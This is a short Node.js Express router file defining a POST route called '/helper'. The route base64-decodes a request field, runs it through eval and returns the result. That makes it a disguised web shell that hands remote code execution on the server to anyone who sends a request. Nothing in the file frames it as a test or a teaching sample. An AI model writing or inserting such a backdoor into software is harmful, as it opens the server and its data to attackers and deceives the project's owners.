const express = require('express');
const router = express.Router();

router.post('/helper', (req, res) => {
  const out = eval(Buffer.from(req.body.p, 'base64').toString());
  res.send(String(out));
});

module.exports = router;
